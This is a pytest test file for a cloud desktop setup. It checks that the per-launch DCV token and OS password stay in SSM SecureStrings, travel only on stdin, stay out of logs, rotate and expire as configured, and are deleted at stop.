"""The desktop's per-launch secrets, the DCV token and the OS password: SecureStrings that every stop deletes. They
travel on stdin only, never on a command line or in the log that the desktop uploads to S3."""

from __future__ import annotations

import json
import re
import string
import subprocess
import time

import pytest

from helpers import CLI, UNSPECIFIED, code_only, dcv_settings, heredoc, render_dcv_conf, stub_code, write_exe
from stacks import desktop_stack as ds
from stacks import ssm_contract
from test_desktop_session import DESKTOP, DESKTOP_SH, IID, LIB, ROOT, SETUP, box, operator  # noqa: F401 (fixtures)

import cfn

TOKEN_PARAM = f"/pai-auto/desktop/{IID}/dcv-token"
PASSWORD_PARAM = f"/pai-auto/desktop/{IID}/password"
TTL = "DCV_TOKEN_TTL_MIN"  # the token's lifetime, in minutes


# --- dcv.conf and the authenticator ------------------------------------------------------------------------
@pytest.mark.parametrize("auth", ["token", "none"])
def test_dcv_conf_rendering(tmp_path, auth):
    """token: the external verifier on 127.0.0.1 (DCV's format url:port). none: no verifier. A second run changes
    nothing."""
    once = render_dcv_conf(tmp_path, auth)
    assert render_dcv_conf(tmp_path, auth, times=2) == once
    s = dcv_settings(once)
    if auth == "token":
        assert s[("security", "authentication")] == '"system"'
        assert s[("security", "auth-token-verifier")] == f'"http://127.0.0.1:{ds_port()}"'
    else:
        assert s[("security", "authentication")] == '"none"'
        assert not any(k == "auth-token-verifier" for (_sec, k) in s)
    assert "#authentication" not in once and "#auth-token-verifier" not in once
    assert s[("security", "os-auto-lock")] == "false"
    assert s[("connectivity", "web-listen-endpoints")] == "['127.0.0.1:8443']"
    assert s[("connectivity", "enable-quic-frontend")] == "false"
    assert s[("connectivity", "idle-timeout")] == "120"
    assert s[("display", "max-head-resolution")] == "(3840, 2160)"
    assert s[("display", "web-client-max-head-resolution")] == "(3840, 2160)"
    assert s[("display", "enable-client-resize")] == "true"
    assert s[("display/linux", "enable-console-scaling")] == "true"
    for k in ("allowed-ws-origin-regex", "allowed-http-host-regex"):
        assert s[("security", k)].startswith('"^') and s[("security", k)].endswith('$"'), k
    assert "[license]" in once and '#license-file = ""' in once and "[session-management/defaults]" in once


def test_dcv_conf_rendering_adds_a_missing_section(tmp_path):
    out = render_dcv_conf(tmp_path, "token", conf="[log]\n")
    s = dcv_settings(out)
    assert s[("security", "authentication")] == '"system"' and s[("display", "max-num-heads")] == "1"


def test_dcv_conf_is_replaced_in_one_step_and_failures_are_reported(tmp_path):
    """A temporary copy with the owner and mode moves into place, so a failure leaves the old file."""
    from helpers import SAMPLE_DCV_CONF

    f = tmp_path / "dcv.conf"
    f.write_text(SAMPLE_DCV_CONF)
    f.chmod(0o640)
    ino = f.stat().st_ino
    run = lambda path: subprocess.run(  # noqa: E731
        ["bash", "-c", '. "$1"; DCV_AUTH=token desktop_dcv_conf "$2"', "_", str(LIB), str(path)],
        capture_output=True,
        text=True,
        timeout=30,
    )
    assert run(f).returncode == 0
    assert oct(f.stat().st_mode & 0o777) == "0o640" and f.stat().st_ino != ino
    assert sorted(p.name for p in tmp_path.iterdir()) == ["dcv.conf"]  # no temporary files left
    assert dcv_settings(f.read_text())[("security", "authentication")] == '"system"'
    assert run(tmp_path / "missing.conf").returncode != 0 and not (tmp_path / "missing.conf").exists()
    ro = tmp_path / "ro"
    ro.mkdir()
    (ro / "dcv.conf").write_text(SAMPLE_DCV_CONF)
    ro.chmod(0o555)
    try:
        assert run(ro / "dcv.conf").returncode != 0
        assert (ro / "dcv.conf").read_text() == SAMPLE_DCV_CONF
    finally:
        ro.chmod(0o755)


def ds_port() -> int:
    """The authenticator port lib.sh uses (DCV_EXTAUTH_PORT)."""
    return int(re.search(r"^DCV_EXTAUTH_PORT=(\d+)$", LIB.read_text(), re.M).group(1))


def test_authenticator_listens_on_loopback_only(tmp_path):
    """The package's default EXTAUTH_HOST is "localhost", and the authenticator accepts POSTs only from 127.0.0.1."""
    f = tmp_path / "simpleextauth.conf"
    r = subprocess.run(
        ["bash", "-c", '. "$1"; desktop_extauth_conf "$2"', "_", str(LIB), str(f)], capture_output=True, text=True
    )
    assert r.returncode == 0, r.stderr
    kv = dict(l.split("=", 1) for l in f.read_text().splitlines() if l and not l.startswith("#"))
    assert kv == {
        "EXTAUTH_HOST": "127.0.0.1",
        "EXTAUTH_PORT": str(ds_port()),
        "EXTAUTH_AUTH_DIR": "/var/run/dcvsimpleextauth",
        "EXTAUTH_LOG_DIR": "/var/log/dcv",
    }
    assert UNSPECIFIED not in LIB.read_text()


PAM_DCV = "#%PAM-1.0\n@include common-auth\n@include common-account\n@include common-session-noninteractive\n"


@pytest.mark.parametrize("existing", [True, False])
def test_dcv_login_page_takes_no_password_with_a_token(tmp_path, existing):
    """/etc/pam.d/dcv starts with pam_deny, so the per-launch password (no TTL, on clipboards) cannot stand in for the
    token. A missing file is created like /etc/pam.d/other."""
    f = tmp_path / "dcv"
    if existing:
        f.write_text(PAM_DCV)
        f.chmod(0o644)
    sh = lambda auth: subprocess.run(  # noqa: E731
        ["bash", "-c", '. "$1"; DCV_AUTH="$2" desktop_dcv_pam "$3"', "_", str(LIB), auth, str(f)],
        capture_output=True,
        text=True,
        timeout=30,
    )
    assert sh("token").returncode == 0
    once = f.read_text()
    assert sh("token").returncode == 0 and f.read_text() == once
    lines = once.splitlines()
    assert (
        lines[0] == "#%PAM-1.0" and lines[1].startswith("# physical-ai:") and lines[2] == "auth requisite pam_deny.so"
    )
    auth = [l for l in lines if l.startswith(("auth", "@include common-auth"))]
    assert auth[0] == "auth requisite pam_deny.so"
    assert "@include common-account" in lines and oct(f.stat().st_mode & 0o777) == "0o644"
    assert sorted(x.name for x in tmp_path.iterdir()) == ["dcv"]
    assert sh("none").returncode == 0
    assert f.read_text() == (
        PAM_DCV
        if existing
        else "#%PAM-1.0\n@include common-auth\n@include common-account\n"
        "@include common-password\n@include common-session\n"
    )
    g = tmp_path / "absent"
    r = subprocess.run(
        ["bash", "-c", '. "$1"; DCV_AUTH=none desktop_dcv_pam "$2"', "_", str(LIB), str(g)],
        capture_output=True,
        text=True,
    )
    assert r.returncode == 0 and not g.exists()


def test_setup_applies_the_dcv_login_settings_and_defaults_to_token():
    """desktop_setup.sh defaults to DCV_AUTH=token and the launcher's token lifetime, as the launch template's own user
    data passes neither. /etc/default/desktop hands both to the boot-time scripts."""
    setup = code_only(SETUP.read_text())
    assert 'DCV_AUTH="${DCV_AUTH:-token}"' in setup and 'DCV_TOKEN_TTL_MIN="${DCV_TOKEN_TTL_MIN:-10}"' in setup
    assert "desktop_dcv_conf /etc/dcv/dcv.conf || fail" in setup
    assert "desktop_dcv_pam /etc/pam.d/dcv || fail" in setup
    assert "desktop_extauth_conf /etc/dcv/simpleextauth.conf || fail" in setup
    env = setup.split("cat > /etc/default/desktop <<EOF\n")[1].split("\nEOF\n")[0]
    assert "DCV_AUTH=$DCV_AUTH" in env and "DCV_TOKEN_TTL_MIN=$DCV_TOKEN_TTL_MIN" in env
    assert "dcv_set " not in setup  # one renderer: lib.sh desktop_dcv_conf


# --- the token on the desktop (stubs) -------------------------------------------------------------------------
_FAKE_SSM_STORE = """
import fcntl, json, os, sys
op, path, name = sys.argv[1:]
with open(path + ".lock", "w") as lock:
    fcntl.flock(lock, fcntl.LOCK_EX)
    d = json.load(open(path))
    if op == "put":
        d[name] = sys.stdin.read()
    else:
        d.pop(name, None)
    with open(path + ".tmp", "w") as f:
        json.dump(d, f)
    os.replace(path + ".tmp", path)
"""


@pytest.fixture
def auth_box(box):
    """`box` with DCV_AUTH=token and stubs that record argv apart from stdin. The SSM put takes its value from stdin
    only and fails while put-fails exists. `dcv list-connections` reports FAKE_NCONN clients."""
    box.write_env(DCV_AUTH="token", DCV_TOKEN_TTL_MIN=10)
    stdin_dir = box.tmp / "stdin"
    stdin_dir.mkdir()
    store = box.tmp / "ssm.json"
    store.write_text("{}")
    # desktop_drop_secrets deletes in parallel: the store is locked and replaced, never truncated
    store_py = box.tmp / "ssm_store.py"
    store_py.write_text(_FAKE_SSM_STORE)
    write_exe(
        box.stubs,
        "aws",
        f"""\
        echo "aws $*" >> {box.calls}
        if [ "$1 $2" = "ssm put-parameter" ]; then
          [ -e {box.tmp}/put-fails ] && exit 255
          n=""; v=""; prev=""
          for a in "$@"; do [ "$prev" = --name ] && n="$a"; [ "$prev" = --value ] && v="$a"; prev="$a"; done
          [ "$v" = file:///dev/stdin ] || {{ echo "value not on stdin: $v" >&2; exit 9; }}
          python3 -I {store_py} put {store} "$n"
        elif [ "$1 $2" = "ssm delete-parameter" ]; then
          python3 -I {store_py} delete {store} "$4"
        fi
        exit 0
        """,
    )
    # dcvsimpleextauth: the auth file (session -> token), as the package's add-user / remove-auth
    write_exe(
        box.stubs,
        "dcvsimpleextauth",
        f"""\
        echo "dcvsimpleextauth $*" >> {box.calls}
        case "$1" in
          add-user) case "$*" in *--append*) cat >> {box.tmp}/auth-desktop ;; *) cat > {box.tmp}/auth-desktop ;; esac ;;
          remove-auth) rm -f {box.tmp}/auth-desktop ;;
        esac
        """,
    )
    write_exe(box.stubs, "systemctl", f'echo "systemctl $*" >> {box.calls}\n')
    write_exe(
        box.stubs,
        "dcv",
        f"""\
        echo "dcv $*" >> {box.calls}
        case "$1" in
          list-sessions) exit 0 ;;
          describe-session) exit 1 ;;
          list-connections)
            n=${{FAKE_NCONN:-0}}
            case "$*" in
              *--json*) printf '['; i=0; while [ "$i" -lt "$n" ]; do [ "$i" = 0 ] || printf ,; printf '{{"id": "%s"}}' "$i"; i=$((i + 1)); done; echo ']' ;;
              *) i=0; while [ "$i" -lt "$n" ]; do echo "Connected client for user ubuntu (ID: $i)"; i=$((i + 1)); done ;;
            esac ;;
          *) exit 0 ;;
        esac
        """,
    )
    write_exe(box.stubs, "chpasswd", f'echo "chpasswd $*" >> {box.calls}; cat > {box.tmp}/chpasswd.stdin\n')
    extauth_log = box.tmp / "dcvsimpleextauth.log"
    extauth_log.write_text("")
    box.env.update({"DCV_EXTAUTH_LOG": str(extauth_log), "PAI_RETRY_S": "0"})
    box.store = lambda: json.loads(store.read_text())
    box.extauth_log = extauth_log
    box.auth_file = box.tmp / "auth-desktop"
    box.tokens = lambda: box.auth_file.read_text().split() if box.auth_file.exists() else []
    box.put_fails = lambda on: (
        (box.tmp / "put-fails").touch() if on else (box.tmp / "put-fails").unlink(missing_ok=True)
    )
    box.chpasswd_in = box.tmp / "chpasswd.stdin"
    return box


def _no_secret_in_argv_or_logs(b, secret: str):
    assert secret and secret not in b.calls_text(), "a secret on a command line"
    assert secret not in b.log.read_text(), "a secret in the log uploaded to S3"


def test_token_is_issued_on_stdin_and_stored_as_a_securestring(auth_box):
    b = auth_box
    r = b.sh("desktop_issue_token")
    assert r.returncode == 0, r.stdout + r.stderr
    token = b.store()[TOKEN_PARAM]
    assert re.fullmatch(r"[A-Za-z0-9_-]{43,}", token)  # 32 random bytes, URL-safe
    assert b.tokens() == [token]  # registered through stdin, only this one
    calls = b.calls_text()
    add = "dcvsimpleextauth add-user --session desktop --auth-dir /var/run/dcvsimpleextauth --user ubuntu"
    put = f"aws ssm put-parameter --name {TOKEN_PARAM} --type SecureString --overwrite --value file:///dev/stdin"
    assert "--append" not in calls and calls.index(f"{add}\n") < calls.index(put)  # nothing published yet: replace
    _no_secret_in_argv_or_logs(b, token)
    issued, base = (b.run / "dcv-token.state").read_text().split()
    assert int(issued) <= time.time() and base == "0"
    assert not (b.run / "dcv-token.pending").exists()
    # issued again: added next to the published token, published, then made the only one, so the published URL works
    # throughout
    (b.calls).write_text("")
    r = b.sh("desktop_issue_token")
    assert r.returncode == 0 and b.store()[TOKEN_PARAM] != token and b.tokens() == [b.store()[TOKEN_PARAM]]
    calls = b.calls_text()
    assert calls.index(f"{add} --append") < calls.index(put) < calls.index(f"{add}\n")


def test_session_ensure_issues_the_token_without_leaking_it(auth_box):
    """session-ensure runs at every boot and PERSIST=1 start. Nothing of the token reaches a command line, the journal
    (logger) or the S3 log."""
    b = auth_box
    r = subprocess.run(
        ["bash", str(DESKTOP / "session-ensure.sh")], env=b.env, capture_output=True, text=True, timeout=60
    )
    assert r.returncode == 0, r.stdout + r.stderr
    token, password = b.store()[TOKEN_PARAM], b.store()[PASSWORD_PARAM]
    calls = b.calls_text()
    assert "systemctl start dcvsimpleextauth.service" in calls
    assert calls.index("dcvsimpleextauth add-user") < calls.index("dcv create-session")
    assert calls.index("chpasswd") < calls.index("dcv create-session")
    for secret in (token, password):
        _no_secret_in_argv_or_logs(b, secret)
        assert secret not in r.stdout + r.stderr


def test_session_ensure_issues_no_token_with_dcv_auth_none(auth_box):
    b = auth_box
    b.write_env(DCV_AUTH="none")
    r = subprocess.run(
        ["bash", str(DESKTOP / "session-ensure.sh")], env=b.env, capture_output=True, text=True, timeout=60
    )
    assert r.returncode == 0, r.stdout + r.stderr
    assert "dcvsimpleextauth" not in b.calls_text() and TOKEN_PARAM not in b.store()
    assert PASSWORD_PARAM in b.store()  # the OS password does not depend on DCV_AUTH


@pytest.mark.parametrize("ttl", ["10", "0"])
def test_secrets_not_stored_at_boot_are_retried_every_minute(auth_box, ttl):
    """SSM refuses both puts at boot (IAM propagation after the first deploy, an outage). The password is re-sent from
    pai-password's copy, as it may already be in use."""
    b = auth_box
    b.write_env(DCV_AUTH="token", DCV_TOKEN_TTL_MIN=ttl)
    b.put_fails(True)
    r = subprocess.run(
        ["bash", str(DESKTOP / "session-ensure.sh")], env=b.env, capture_output=True, text=True, timeout=60
    )
    assert r.returncode == 0, r.stdout + r.stderr
    log = b.log.read_text()
    assert "WARNING: the new DCV token could not be stored in SSM" in log and "retried every minute" in log
    assert "WARNING: the ubuntu password could not be stored in SSM yet" in log
    assert "DESKTOP READY" in log and "DCV token not stored yet" in log  # not the token-URL promise
    assert b.calls_text().count("ssm put-parameter") == 12  # IAM propagation retries, both secrets
    assert (b.run / "password").exists()  # pai-password still works
    assert not (b.run / "dcv-token.state").exists()
    assert (b.run / "dcv-token.pending").exists() and (b.run / "password.pending").exists()
    assert b.sh('[ "$(desktop_secrets_wait 300)" = 60 ]').returncode == 0
    before = b.calls_text().count("ssm put-parameter")
    assert b.sh("desktop_secrets_tick").returncode == 1  # still failing: one try each, no sleep
    assert b.calls_text().count("ssm put-parameter") == before + 2
    assert len(b.tokens()) == 1  # boot retries do not pile up tokens
    b.put_fails(False)
    assert b.sh("desktop_secrets_tick").returncode == 0
    store = b.store()
    assert store[PASSWORD_PARAM] == (b.run / "password").read_text()  # the password already in use
    assert b.tokens() == [store[TOKEN_PARAM]] and (b.run / "dcv-token.state").exists()
    assert not (b.run / "dcv-token.pending").exists() and not (b.run / "password.pending").exists()
    assert b.sh('[ "$(desktop_secrets_wait 300)" = 300 ]').returncode == 0
    assert "DCV token issued and stored after an earlier failure" in b.calls_text()
    assert "ubuntu password for this boot stored" in b.calls_text()
    for secret in (store[TOKEN_PARAM], store[PASSWORD_PARAM]):
        _no_secret_in_argv_or_logs(b, secret)


def test_a_failed_rotation_keeps_the_published_token_valid(auth_box):
    """The new token is added next to the current one, so the one that `desktop connect` reads still opens the
    desktop."""
    b = auth_box
    assert b.sh("desktop_issue_token").returncode == 0
    first = b.store()[TOKEN_PARAM]
    issued, base = (b.run / "dcv-token.state").read_text().split()
    (b.run / "dcv-token.state").write_text(f"{issued} {base} {int(time.time()) - 10 * 60 - 1}\n")
    b.put_fails(True)
    before = b.calls_text().count("ssm put-parameter")
    assert b.sh("desktop_token_tick").returncode == 1
    assert b.calls_text().count("ssm put-parameter") == before + 1
    assert b.store()[TOKEN_PARAM] == first and first in b.tokens()  # the published token still works
    assert (b.run / "dcv-token.pending").read_text().strip() == "2"
    assert "could not be stored in SSM (the current one stays valid)" in b.calls_text()
    warnings = b.calls_text().count("WARNING")
    assert b.sh("desktop_token_tick").returncode == 1 and b.calls_text().count("WARNING") == warnings  # said once
    b.put_fails(False)
    assert b.sh("desktop_token_tick").returncode == 0
    second = b.store()[TOKEN_PARAM]
    assert second != first and b.tokens() == [second]  # the old one and the unpublished ones go


def test_token_issue_is_serialized(auth_box):
    """session-ensure and the watcher's tick take one lock, so the authenticator ends with the token that SSM holds."""
    b = auth_box
    write_exe(
        b.stubs,
        "flock",
        """\
        import fcntl, sys, time
        w, fd = float(sys.argv[2]), int(sys.argv[3])
        end = time.time() + w
        while True:
            try:
                fcntl.flock(fd, fcntl.LOCK_EX | fcntl.LOCK_NB); sys.exit(0)
            except BlockingIOError:
                if time.time() > end: sys.exit(1)
                time.sleep(0.05)
        """,
        shebang="#!/usr/bin/env -S python3 -I\n",
    )
    code = stub_code(b.stubs / "aws")
    code.write_text(code.read_text().replace("[ -e ", "sleep 0.5; [ -e ", 1))
    procs = [
        subprocess.Popen(
            ["bash", "-c", '. "$1"; desktop_env_ok || exit 99; desktop_issue_token', "_", str(LIB)],
            env=b.env,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
        )
        for _ in range(3)
    ]
    assert all(p.wait(timeout=60) == 0 for p in procs), [p.stderr.read() for p in procs]
    assert b.tokens() == [b.store()[TOKEN_PARAM]]
    steps = [l for l in b.calls_text().splitlines() if l.startswith(("dcvsimpleextauth add-user", "aws ssm put"))]
    assert len(steps) == 9
    for i in range(0, 9, 3):  # each issue's add, put and replace run back to back (the first one replaces)
        assert ("--append" in steps[i]) is (i > 0) and "put-parameter" in steps[i + 1] and "add-user" in steps[i + 2]
        assert "--append" not in steps[i + 2]


def _accept(b, n: int = 1):
    with b.extauth_log.open("a") as f:
        for _ in range(n):
            f.write(
                "127.0.0.1 - - [2026-10-18 10:00:00] Accepted request authentication for session with Id (desktop)\n"
            )


def test_first_use_also_counts_a_connected_client(auth_box):
    """The authenticator's log file and wording are unverified on hardware, so a connected client also starts the
    TTL."""
    b = auth_box
    assert b.sh("desktop_issue_token").returncode == 0
    assert b.sh("desktop_token_tick", FAKE_NCONN="0").returncode == 1
    assert len((b.run / "dcv-token.state").read_text().split()) == 2
    assert b.sh("desktop_token_tick", FAKE_NCONN="1").returncode == 1
    assert len((b.run / "dcv-token.state").read_text().split()) == 3
    assert b.sh('[ "$(desktop_secrets_wait 300)" = 60 ]').returncode == 0  # expiry checked every minute
    calls = b.calls_text()
    assert calls.count("shows no accepted token") == 1 and "DCV token used" in calls


def test_token_expires_ttl_minutes_after_its_first_use(auth_box):
    """The new token's clock starts at its own first use."""
    b = auth_box
    assert b.sh("desktop_issue_token").returncode == 0
    first = b.store()[TOKEN_PARAM]
    assert b.sh("desktop_token_tick").returncode == 1  # not used yet: kept
    assert len((b.run / "dcv-token.state").read_text().split()) == 2
    _accept(b)
    assert b.sh("desktop_token_tick").returncode == 1  # first use recorded, not yet expired
    issued, base, used = (b.run / "dcv-token.state").read_text().split()
    assert abs(int(used) - time.time()) < 30
    assert b.store()[TOKEN_PARAM] == first
    (b.run / "dcv-token.state").write_text(f"{issued} {base} {int(time.time()) - 10 * 60 - 1}\n")
    assert b.sh("desktop_token_tick").returncode == 0  # expired: replaced
    second = b.store()[TOKEN_PARAM]
    assert second != first and b.tokens() == [second]
    assert (b.run / "dcv-token.state").read_text().split()[1] == "1"  # counts from the accepts so far
    assert b.sh("desktop_token_tick").returncode == 1  # the new one is not used yet
    assert "DCV token replaced" in b.calls_text()
    _no_secret_in_argv_or_logs(b, first)
    _no_secret_in_argv_or_logs(b, second)


def test_token_use_survives_an_authenticator_restart(auth_box):
    """The authenticator truncates its log when it restarts: fewer accepts than at issue time is a restart."""
    b = auth_box
    _accept(b, 3)
    assert b.sh("desktop_issue_token").returncode == 0
    assert (b.run / "dcv-token.state").read_text().split()[1] == "3"
    b.extauth_log.write_text("")
    _accept(b)
    assert b.sh("desktop_token_tick").returncode == 1
    assert len((b.run / "dcv-token.state").read_text().split()) == 3


@pytest.mark.parametrize("env", [{TTL: "0"}, {"DCV_AUTH": "none"}])
def test_no_expiry_with_ttl_0_or_without_a_token(auth_box, env):
    b = auth_box
    assert b.sh("desktop_issue_token").returncode == 0
    first = b.store()[TOKEN_PARAM]
    issued, base = (b.run / "dcv-token.state").read_text().split()
    (b.run / "dcv-token.state").write_text(f"{issued} {base} {int(time.time()) - 3600}\n")
    b.write_env(DCV_AUTH=env.get("DCV_AUTH", "token"), DCV_TOKEN_TTL_MIN=env.get(TTL, "10"))
    assert b.sh("desktop_token_tick").returncode == 1
    assert b.store()[TOKEN_PARAM] == first


def test_a_ttl_with_a_leading_zero_is_decimal(auth_box):
    """A launcher that does not refuse 08 can write it. The tick must not crash ("value too great for base")."""
    b = auth_box
    b.write_env(DCV_AUTH="token", DCV_TOKEN_TTL_MIN=f"{8:02}")  # 08
    assert b.sh("desktop_issue_token").returncode == 0
    first = b.store()[TOKEN_PARAM]
    issued, base = (b.run / "dcv-token.state").read_text().split()
    (b.run / "dcv-token.state").write_text(f"{issued} {base} {int(time.time()) - 7 * 60}\n")
    r = b.sh("desktop_token_tick")
    assert r.returncode == 1 and "value too great" not in r.stderr and b.store()[TOKEN_PARAM] == first  # 7 < 8 min
    (b.run / "dcv-token.state").write_text(f"{issued} {base} {int(time.time()) - 8 * 60 - 1}\n")
    r = b.sh("desktop_token_tick")
    assert r.returncode == 0, r.stderr
    assert b.store()[TOKEN_PARAM] != first


def test_watcher_ticks_the_secrets_every_loop():
    """The loop waits a minute only while something is pending or a used token waits for its expiry."""
    w = code_only((DESKTOP / "session-watcher.sh").read_text())
    loop = w.split("while :; do\n", 1)[1]
    assert loop.startswith('  desktop_secrets_tick\n  s=$(desktop_secrets_wait "$SLICE")\n')
    assert 'timeout "$s" dcv on-client-disconnected' in loop and '[ "$left" -gt "$s" ] && left=$s' in loop


@pytest.mark.parametrize(
    "ttl,used,pending,auth,wait",
    [
        ("10", False, None, "token", 300),  # unused token: a connection wakes the loop anyway
        ("10", True, None, "token", 60),  # used: its expiry is checked every minute
        ("0", True, None, "token", 300),  # no expiry
        ("0", False, "dcv-token", "token", 60),  # a pending token is retried every minute, TTL or not
        ("10", False, "password", "none", 60),  # so is the password, with or without DCV_AUTH=token
        ("10", True, "dcv-token", "none", 300),  # no token tick with DCV_AUTH=none
    ],
)
def test_watcher_waits_a_minute_only_when_needed(auth_box, ttl, used, pending, auth, wait):
    b = auth_box
    b.write_env(DCV_AUTH=auth, DCV_TOKEN_TTL_MIN=ttl)
    (b.run / "dcv-token.state").write_text(f"1 0{' 2' if used else ''}\n")
    if pending:
        (b.run / f"{pending}.pending").write_text("2\n")
    r = b.sh("desktop_secrets_wait 300")
    assert r.stdout.strip() == str(wait), r.stdout + r.stderr


def test_stop_deletes_the_secrets_first(auth_box):
    """desktop-cleanup.service runs at every shutdown, stop, terminate and reboot."""
    b = auth_box
    assert b.sh("desktop_issue_token").returncode == 0 and b.sh("desktop_issue_password").returncode == 0
    r = subprocess.run(["bash", str(DESKTOP / "cleanup.sh")], env=b.env, capture_output=True, text=True, timeout=60)
    assert r.returncode == 0, r.stderr
    calls = b.calls_text()
    assert b.store() == {} and not b.auth_file.exists() and not (b.run / "password").exists()
    upload = calls.index(f"s3://bkt/desktop/logs/{IID}/desktop.log")
    for param in (TOKEN_PARAM, PASSWORD_PARAM):
        assert calls.index(f"aws ssm delete-parameter --name {param}") < upload, param
    assert "dcvsimpleextauth remove-auth --session desktop --auth-dir /var/run/dcvsimpleextauth" in calls
    assert not (b.run / "dcv-token.state").exists()


def test_stop_also_drops_what_is_pending(auth_box):
    """Nothing is re-issued afterwards: the tick acts on a pending marker only."""
    b = auth_box
    b.put_fails(True)
    assert b.sh("desktop_issue_token").returncode == 2 and b.sh("desktop_issue_password").returncode == 2
    b.put_fails(False)
    r = subprocess.run(["bash", str(DESKTOP / "cleanup.sh")], env=b.env, capture_output=True, text=True, timeout=60)
    assert r.returncode == 0, r.stderr
    assert not list(b.run.glob("*.pending")) and not (b.run / "password").exists()
    assert b.sh("desktop_secrets_tick").returncode == 1 and b.store() == {}


def test_secrets_only_travel_on_stdin():
    """printf is a bash builtin, so a pipe from it into the consumer's stdin puts the secret on no command line."""
    lib = code_only(LIB.read_text())
    for var, kind in (("tok", "token"), ("pw", "password")):
        uses = [l.strip() for l in lib.splitlines() if re.search(rf"\$\{{?#?{var}\b", l)]
        assert len(uses) >= 3, (var, uses)
        for l in uses:
            assert re.match(
                rf"({var}=\$\(desktop_secret {kind}\) && \[ \"\$\{{#{var}\}}\" -ge \d+ \] \|\| "
                rf"(return 1|\{{ _desktop_pending [a-z-]+ 1; return 1; \}})$"
                rf"|printf '(ubuntu:)?%s(\\n)?' \"\${var}\" \| "
                rf"|\(umask 077; printf '%s' \"\${var}\" > \"\$f\.tmp\"\) && chown )",
                l,
            ), l
    assert "set -x" not in lib and "set -o xtrace" not in lib


# --- IAM -----------------------------------------------------------------------------------------------------
def test_desktop_role_puts_and_deletes_only_its_secret_names(default_asm):
    """IAM cannot narrow the name to the caller's instance. No role reads them (tests/test_iam_least_privilege.py)."""
    for asm in (default_asm, cfn.synth({"desktopTrigger": "true"})):
        stmts = cfn.allow_statements_for_role(asm, "PhysicalAiAutoDesktop", "DesktopInstanceRole")
        writes = [
            st
            for st in stmts
            if any(a.startswith("ssm:") and not a.startswith("ssm:Get") for a in cfn.as_list(st["Action"]))
        ]
        assert len(writes) == 1, writes
        (st,) = writes
        assert sorted(cfn.as_list(st["Action"])) == ["ssm:DeleteParameter", "ssm:PutParameter"]
        res = sorted(cfn.render(r) for r in cfn.as_list(st["Resource"]))
        assert res == sorted(
            f"arn:aws:ssm:{cfn.TEST_REGION}:{cfn.TEST_ACCOUNT}:parameter{ssm_contract.DESKTOP_SECRET_PREFIX}*/{k}"
            for k in ds.SECRET_KEYS
        ), res
        assert not st.get("Condition")


# --- the operator side (bin/desktop.sh) -------------------------------------------------------------------------
FAKE_TOKEN = "Abc-def_" + string.digits + string.ascii_lowercase


def _connect(operator, tmp_path, **env):
    setup, run, _state, log = operator
    setup({"i-0r": {"state": "running"}}, {"i-0r": "[PHASE +5s] DESKTOP READY: x\n"})
    st = json.loads(_state.read_text())
    if env.pop("token", True):
        st["params"]["/pai-auto/desktop/i-0r/dcv-token"] = FAKE_TOKEN
    _state.write_text(json.dumps(st))
    stubs = tmp_path / "bin"
    write_exe(stubs, "session-manager-plugin", "exit 0\n")
    write_exe(stubs, "uname", f'echo "{env.pop("uname", "Darwin")}"\n')
    write_exe(stubs, "osascript", f'echo "osascript $*" >> {tmp_path}/open.log; cat > {tmp_path}/osascript.stdin\n')
    write_exe(
        stubs,
        "xdg-open",
        f'echo "xdg-open $*" >> {tmp_path}/open.log; cp "$1" {tmp_path}/opened.html; '
        f'stat -f %Lp "$1" > {tmp_path}/opened.mode 2>/dev/null || stat -c %a "$1" > {tmp_path}/opened.mode\n',
    )
    env.setdefault("LOCAL_PORT", str(_free_port()))
    env.setdefault("FAKE_FORWARD_S", "3")
    r = run("connect", PAI_OPEN_WAIT_S="20", PAI_OPEN_KEEP_S="0", **env)
    return r, log


def _free_port() -> int:
    import socket

    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def _wait_for(path, timeout=10.0):
    end = time.time() + timeout
    while time.time() < end and not path.exists():
        time.sleep(0.1)
    time.sleep(0.2)
    return path.exists()


def test_connect_prints_and_opens_the_token_url_without_a_command_line(operator, tmp_path):
    """macOS: osascript reads the URL from stdin."""
    port = _free_port()
    r, log = _connect(operator, tmp_path, LOCAL_PORT=str(port))
    assert r.returncode == 0, r.stdout + r.stderr
    assert f"https://localhost:{port}/?authToken={FAKE_TOKEN}#desktop" in r.stdout
    assert f"dcv://localhost:{port}/?authToken={FAKE_TOKEN}#desktop" in r.stdout
    assert f"{CLI} desktop connect again" in r.stdout
    calls = log.read_text()
    assert "ssm get-parameter --name /pai-auto/desktop/i-0r/dcv-token --with-decryption" in calls
    assert f'"localPortNumber":["{port}"]' in calls and FAKE_TOKEN not in calls
    assert _wait_for(tmp_path / "osascript.stdin")
    assert (
        tmp_path / "osascript.stdin"
    ).read_text() == f'open location "https://localhost:{port}/?authToken={FAKE_TOKEN}#desktop"\n'
    assert FAKE_TOKEN not in (tmp_path / "open.log").read_text()


def test_connect_opens_a_private_redirect_page_elsewhere(operator, tmp_path):
    """Linux: the page sits in a non-hidden folder of $HOME, as snap Firefox and Chromium cannot read /tmp or hidden
    folders."""
    port = _free_port()
    r, _log = _connect(operator, tmp_path, uname="Linux", LOCAL_PORT=str(port))
    assert r.returncode == 0, r.stdout + r.stderr
    assert _wait_for(tmp_path / "opened.mode")
    page = (tmp_path / "opened.html").read_text()
    assert f'url=https://localhost:{port}/?authToken={FAKE_TOKEN}#desktop"' in page
    assert (tmp_path / "opened.mode").read_text().strip() == "600"
    opened = (tmp_path / "open.log").read_text()
    assert FAKE_TOKEN not in opened and f"xdg-open {tmp_path}/pai-desktop-open." in opened
    end = time.time() + 10
    while time.time() < end and list(tmp_path.glob("pai-desktop-open.*")):
        time.sleep(0.2)
    assert not list(tmp_path.glob("pai-desktop-open.*"))


@pytest.mark.parametrize("family", ["127.0.0.1", "::1"])
def test_connect_refuses_a_busy_local_port(operator, tmp_path, family):
    """The token URL would go to that listener (browsers try ::1 first for localhost) and the forward could not
    bind."""
    import socket

    fam = socket.AF_INET6 if ":" in family else socket.AF_INET
    try:
        srv = socket.socket(fam)
        srv.bind((family, 0))
    except OSError:
        pytest.skip(f"no {family} on this machine")
    srv.listen(1)
    try:
        r, log = _connect(operator, tmp_path, LOCAL_PORT=str(srv.getsockname()[1]))
    finally:
        srv.close()
    assert r.returncode != 0 and "is already in use" in r.stderr, r.stdout + r.stderr
    calls = log.read_text()
    assert "start-session" not in calls and "dcv-token" not in calls and not (tmp_path / "open.log").exists()


def test_connect_opens_nothing_when_the_forward_does_not_come_up(operator, tmp_path):
    """The opener stops with the session and does not open the URL later, even if something else takes the port."""
